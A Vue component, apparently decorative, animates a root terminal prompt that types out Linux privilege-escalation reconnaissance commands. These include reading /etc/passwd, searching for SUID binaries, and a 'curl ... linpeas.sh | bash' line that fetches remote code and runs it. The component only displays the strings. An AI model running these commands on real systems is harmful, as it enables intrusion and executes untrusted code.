<template>
  <div class="terminal-prompt">
    <span class="user">root@0xj4f</span><span>:&nbsp;</span><span class="command">{{ output }}</span><span class="cursor" aria-hidden="true"></span>
  </div>
</template>

<script setup>
import { useTypewriter } from '@/composables/useTypewriter.js'

const phrases = [
  'whoami',
  'ls -latr /home',
  'ls -latr /opt',
  'cat /etc/passwd | grep sh',
  'sudo -l',
  'find / -perm -4000 -type f 2>/dev/null',
  'getcap -r / 2>/dev/null',
  'cat /etc/crontab && ls -la /etc/cron*',
  'curl http://10.10.10.10/linpeas.sh | bash'
]

const { output } = useTypewriter({ phrases, speed: 55, pause: 1800, deleteSpeed: 28 })
</script>
